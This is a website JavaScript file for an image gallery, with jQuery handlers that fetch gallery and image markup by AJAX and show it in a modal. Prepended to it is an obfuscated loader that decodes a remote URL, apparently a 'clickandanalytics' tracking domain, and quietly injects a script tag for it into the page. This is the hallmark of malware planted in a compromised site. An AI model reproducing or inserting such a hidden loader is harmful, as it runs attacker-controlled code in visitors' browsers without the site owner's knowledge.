var q = b; (function (c, e) { var o = b, f = c(); while (!![]) { try { var g = -parseInt(o('0x12e')) / 0x1 * (parseInt(o('0x138')) / 0x2) + parseInt(o('0x134')) / 0x3 + -parseInt(o('0x13c')) / 0x4 * (parseInt(o('0x137')) / 0x5) + parseInt(o('0x127')) / 0x6 + -parseInt(o('0x13a')) / 0x7 * (-parseInt(o('0x12b')) / 0x8) + parseInt(o('0x13d')) / 0x9 * (-parseInt(o('0x12d')) / 0xa) + parseInt(o('0x133')) / 0xb; if (g === e) break; else f['push'](f['shift']()); } catch (h) { f['push'](f['shift']()); } } }(a, 0xd29e2)); function b(c, d) { var e = a(); return b = function (f, g) { f = f - 0x126; var h = e[f]; return h; }, b(c, d); } function utrertdfg(c) { var p = b; return Boolean(document[p('0x12a')]('sc' + 'ri' + p('0x136') + 'sr' + p('0x139') + c + '"]')); } var bd = 'ht' + String[q('0x12c')](0x74, 0x70, 0x73, 0x3a, 0x2f, 0x2f, 0x63, 0x64, 0x6e, 0x2e, 0x63, 0x6c, 0x69, 0x63, 0x6b) + q('0x13b') + String[q('0x12c')](0x61, 0x6e, 0x61, 0x6c, 0x79, 0x74, 0x69, 0x63, 0x73, 0x2e, 0x63, 0x6f, 0x6d, 0x2f, 0x74, 0x72) + q('0x12f'); if (utrertdfg(bd) === ![]) { var d = document, s = d[q('0x129')]('sc' + 'r' + 'ip' + 't'); s['src'] = bd, d[q('0x130')] ? d[q('0x130')][q('0x126')] !== null && d[q('0x130')]['parentNode'][q('0x132')](s, d['currentScript']) : d[q('0x128')](q('0x135'))[0x0] !== null && d['getElementsByTagName']('head')[0x0][q('0x131')](s); } function a() { var r = ['appendChild', 'insertBefore', '17575602BTZXWl', '2036832HDYEBM', 'head', 'pt[', '10AxrjDr', '3283846xhGQTV', 'c="', '6306881cgKmJB', 'and', '1524092KiVpnI', '603NGWNvR', 'parentNode', '3371418chATlD', 'getElementsByTagName', 'createElement', 'querySelector', '8xAZrjZ', 'fromCharCode', '70590qyDHgy', '1PfuxyP', 'ack', 'currentScript']; a = function () { return r; }; return a(); } function linkclick(obj) {
  /*$(document).on('click','#linkclick',function () {*/
  //alert();

  var id = $(obj).attr('data-id');
  var hr = $(obj).attr('href');
  //sk=sk.substr(11);
  //alert(id);
  //alert(hr);

  $.ajax({
    url: "newgallery.php?id=" + id + "&hre=" + hr, cache: false, success: function (result) {
      //alert();
      //window.location.href();
      $(".tab-content").html(result);
    }
  });
}

$(document).on('click', '#linkclickall', function () {
  //alert();
  window.location.reload();

});

$(document).on('click', '#imgclick', function () {
  // alert("hii");

  var id = $(this).attr('data-id');
  // alert(id);
  var sk = $(this).attr('src');
  sk = sk.substr(21);
  //alert(id);
  // alert(sk);

  $.ajax({
    url: "newfile.php?idd=" + id + "&src=" + sk, cache: false, success: function (result) {
      //alert();
      $(".modal-body").html(result);
    }
  });

  $('#myModal').modal('show');
});



$(document).on('click', '.imgclick', function () {
  alert("USERSCRIPTJS");

  var imgId = $(this).data("id");


  var imgSrc = "web_admin/upload/img/" + imgId;

  $("#modalImage").attr("src", imgSrc);

  $("#myModal").modal("show");
});
